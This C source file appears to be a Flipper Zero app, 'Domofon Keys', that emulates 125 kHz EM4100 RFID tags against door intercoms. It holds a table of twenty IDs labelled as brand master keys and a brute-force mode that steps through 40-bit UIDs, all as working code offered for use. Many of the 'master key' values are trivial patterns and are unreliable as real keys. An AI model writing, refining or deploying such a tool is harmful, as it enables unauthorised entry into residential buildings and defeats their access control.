/* Domofon Keys - 125 kHz intercom master keys and UID brute force.
 *
 * EM4100 emulation, waveform layout taken from the stock lfrfid worker:
 * one array entry = one carrier period. duration = period - 1 (ARR),
 * pulse = high time inside the period (CCR), 0 = silence.
 * Carrier period is 64 timer ticks, half-bit is 32 periods.
 */

#include <furi.h>
#include <furi_hal.h>
#include <furi_hal_rfid.h>
#include <gui/gui.h>
#include <notification/notification.h>
#include <notification/notification_messages.h>
#include <stdio.h>
#include <string.h>

#define KEY_COUNT 20
#define EM_BITS 64
#define EM_PERIOD_TICKS 64
#define EM_HIGH_TICKS 32
#define EM_PERIODS_PER_HALF 32
#define EM_PERIODS (EM_BITS * 2 * EM_PERIODS_PER_HALF)

typedef enum {
    ScreenMenu,
    ScreenRun,
} Screen;

typedef struct {
    const char* name;
    uint8_t id[5];
} Key;

static const Key keys[KEY_COUNT] = {
    {"Metakom",     {0x01, 0x00, 0x00, 0x00, 0x00}},
    {"Metakom 2",   {0x00, 0x00, 0x00, 0x00, 0x01}},
    {"Metakom-M",   {0x0E, 0x00, 0x00, 0x00, 0x00}},
    {"Tagan",       {0x02, 0x00, 0x00, 0x00, 0x00}},
    {"Factorial",   {0x03, 0x00, 0x00, 0x00, 0x00}},
    {"StroyMaster", {0x04, 0x00, 0x00, 0x00, 0x00}},
    {"Key-Service", {0x05, 0x00, 0x00, 0x00, 0x00}},
    {"Elite",       {0x06, 0x00, 0x00, 0x00, 0x00}},
    {"Real",        {0x07, 0x00, 0x00, 0x00, 0x00}},
    {"Cyfral",      {0x08, 0x00, 0x00, 0x00, 0x00}},
    {"Comax",       {0x09, 0x00, 0x00, 0x00, 0x00}},
    {"Vizit",       {0x0A, 0x00, 0x00, 0x00, 0x00}},
    {"Tekom",       {0x0B, 0x00, 0x00, 0x00, 0x00}},
    {"Solo",        {0x0C, 0x00, 0x00, 0x00, 0x00}},
    {"Rainmann",    {0x0D, 0x00, 0x00, 0x00, 0x00}},
    {"Service 0F",  {0x0F, 0x00, 0x00, 0x00, 0x00}},
    {"All zero",    {0x00, 0x00, 0x00, 0x00, 0x00}},
    {"All FF",      {0xFF, 0xFF, 0xFF, 0xFF, 0xFF}},
    {"Prox 01",     {0x01, 0x02, 0x03, 0x04, 0x05}},
    {"Prox 02",     {0x0A, 0x0B, 0x0C, 0x0D, 0x0E}},
};

typedef struct {
    Gui* gui;
    ViewPort* view_port;
    FuriMutex* mutex;
    NotificationApp* notification;
    FuriThread* thread;
    volatile bool running;
    volatile bool exiting;
    Screen screen;
    uint8_t cursor;
    uint8_t index;
    bool brute;
    uint32_t counter;
    uint8_t id[5];
    uint32_t em_dur[EM_PERIODS];
    uint32_t em_pulse[EM_PERIODS];
} App;

static void em_build(App* app) {
    uint64_t frame = 0;

    /* 9 header ones */
    for(uint8_t i = 0; i < 9; i++) frame = (frame << 1) | 1;

    /* 10 nibbles, each preceded by an even row parity bit */
    for(uint8_t nib = 0; nib < 10; nib++) {
        uint8_t src = app->id[nib / 2];
        uint8_t val = (nib % 2) ? (src & 0x0F) : (src >> 4);
        uint8_t ones = 0;

        for(uint8_t k = 0; k < 4; k++) {
            if(val & (8 >> k)) ones++;
        }
        frame = (frame << 1) | ((ones & 1) == 0);
        for(uint8_t k = 0; k < 4; k++) {
            frame = (frame << 1) | ((val & (8 >> k)) != 0);
        }
    }

    /* 4 column parity bits */
    for(uint8_t c = 0; c < 4; c++) {
        uint8_t sum = 0;
        for(uint8_t r = 0; r < 10; r++) {
            uint8_t src = app->id[r / 2];
            uint8_t val = (r % 2) ? (src & 0x0F) : (src >> 4);
            sum += (val & (8 >> c)) != 0;
        }
        frame = (frame << 1) | (sum & 1);
    }

    /* stop bit */
    frame = (frame << 1) | 0;

    uint32_t n = 0;
    for(uint8_t bit = 0; bit < EM_BITS; bit++) {
        bool level = (frame >> (EM_BITS - 1 - bit)) & 1;
        for(uint8_t half = 0; half < 2; half++) {
            bool on = (half == 0) ? level : !level;
            for(uint8_t p = 0; p < EM_PERIODS_PER_HALF; p++) {
                app->em_dur[n] = EM_PERIOD_TICKS - 1;
                app->em_pulse[n] = on ? EM_HIGH_TICKS : 0;
                n++;
            }
        }
    }
}

static void rfid_dma_callback(bool half, void* context) {
    UNUSED(half);
    UNUSED(context);
}

static int32_t rfid_thread(void* ctx) {
    App* app = ctx;
    furi_hal_rfid_tim_emulate_dma_start(
        app->em_dur, app->em_pulse, EM_PERIODS, rfid_dma_callback, app);
    while(app->running) {
        furi_delay_ms(50);
    }
    furi_hal_rfid_tim_emulate_dma_stop();
    furi_hal_rfid_pins_reset();
    return 0;
}

static void draw_callback(Canvas* canvas, void* ctx) {
    App* app = ctx;
    furi_mutex_acquire(app->mutex, FuriWaitForever);

    canvas_set_color(canvas, ColorWhite);
    canvas_draw_box(canvas, 0, 0, 128, 64);
    canvas_set_color(canvas, ColorBlack);
    canvas_draw_box(canvas, 0, 0, 128, 12);
    canvas_set_color(canvas, ColorWhite);
    canvas_set_font(canvas, FontSecondary);
    canvas_draw_str(canvas, 3, 10, "DOMOFON KEYS");
    canvas_set_color(canvas, ColorBlack);

    if(app->screen == ScreenMenu) {
        uint8_t y = app->cursor == 0 ? 26 : 36;
        canvas_draw_str(canvas, 6, 26, "Keys");
        canvas_draw_str(canvas, 6, 36, "Brute force");
        canvas_draw_box(canvas, 2, y - 8, 124, 10);
        canvas_set_color(canvas, ColorWhite);
        canvas_draw_str(canvas, 6, y, app->cursor == 0 ? "Keys" : "Brute force");
        canvas_set_color(canvas, ColorBlack);
        canvas_draw_str_aligned(canvas, 125, 62, AlignRight, AlignBottom, "OK >");
    } else {
        char s[24];
        canvas_draw_str(canvas, 3, 24, app->brute ? "brute" : keys[app->index].name);
        canvas_set_font(canvas, FontPrimary);
        snprintf(
            s,
            sizeof(s),
            "%02X%02X%02X%02X%02X",
            app->id[0],
            app->id[1],
            app->id[2],
            app->id[3],
            app->id[4]);
        canvas_draw_str(canvas, 3, 38, s);
        canvas_set_font(canvas, FontSecondary);
        snprintf(s, sizeof(s), "try %lu", (unsigned long)app->counter);
        canvas_draw_str(canvas, 3, 50, s);
        canvas_draw_str(canvas, 3, 62, app->brute ? "OK next" : "OK next key");
        canvas_draw_str_aligned(canvas, 125, 62, AlignRight, AlignBottom, "BACK stop");
    }

    furi_mutex_release(app->mutex);
}

static void stop_emul(App* app) {
    if(!app->running) return;
    app->running = false;
    furi_thread_flags_set(furi_thread_get_id(app->thread), 1);
    furi_thread_join(app->thread);
    furi_thread_free(app->thread);
    app->thread = NULL;
    notification_message(app->notification, &sequence_blink_stop);
}

static void start_emul(App* app) {
    app->counter = 0;
    em_build(app);
    app->running = true;
    app->thread = furi_thread_alloc_ex("DomofonRfid", 2048, rfid_thread, app);
    furi_thread_start(app->thread);
    notification_message(app->notification, &sequence_blink_start_blue);
}

static void input_callback(InputEvent* event, void* ctx) {
    App* app = ctx;
    if(event->type != InputTypeShort && event->type != InputTypeRepeat) return;

    furi_mutex_acquire(app->mutex, FuriWaitForever);

    if(app->screen == ScreenMenu) {
        if(event->key == InputKeyUp || event->key == InputKeyDown) {
            app->cursor = (app->cursor + 1) % 2;
        } else if(event->key == InputKeyOk) {
            app->index = 0;
            app->brute = app->cursor == 1;
            memcpy(app->id, keys[0].id, 5);
            if(app->brute) memset(app->id, 0, 5);
            app->screen = ScreenRun;
            furi_mutex_release(app->mutex);
            start_emul(app);
            view_port_update(app->view_port);
            return;
        } else if(event->key == InputKeyBack) {
            app->exiting = true;
        }
    } else {
        if(event->key == InputKeyBack) {
            furi_mutex_release(app->mutex);
            stop_emul(app);
            app->screen = ScreenMenu;
            view_port_update(app->view_port);
            return;
        }
        if(event->key == InputKeyOk) {
            app->counter++;
            if(app->brute) {
                for(int8_t i = 4; i >= 0; i--) {
                    if(++app->id[i]) break;
                }
            } else {
                app->index = (app->index + 1) % KEY_COUNT;
                memcpy(app->id, keys[app->index].id, 5);
            }
            em_build(app);
        }
    }

    furi_mutex_release(app->mutex);
    view_port_update(app->view_port);
}

int32_t domofon_app(void* p) {
    UNUSED(p);

    App* app = malloc(sizeof(App));
    memset(app, 0, sizeof(App));
    app->mutex = furi_mutex_alloc(FuriMutexTypeNormal);
    app->notification = furi_record_open(RECORD_NOTIFICATION);
    app->screen = ScreenMenu;

    furi_hal_rfid_init();

    app->view_port = view_port_alloc();
    view_port_draw_callback_set(app->view_port, draw_callback, app);
    view_port_input_callback_set(app->view_port, input_callback, app);

    app->gui = furi_record_open(RECORD_GUI);
    gui_add_view_port(app->gui, app->view_port, GuiLayerFullscreen);

    while(!app->exiting) {
        furi_delay_ms(50);
    }

    stop_emul(app);
    furi_hal_rfid_pins_reset();
    gui_remove_view_port(app->gui, app->view_port);
    view_port_free(app->view_port);
    furi_record_close(RECORD_GUI);
    furi_record_close(RECORD_NOTIFICATION);
    furi_mutex_free(app->mutex);
    free(app);
    return 0;
}
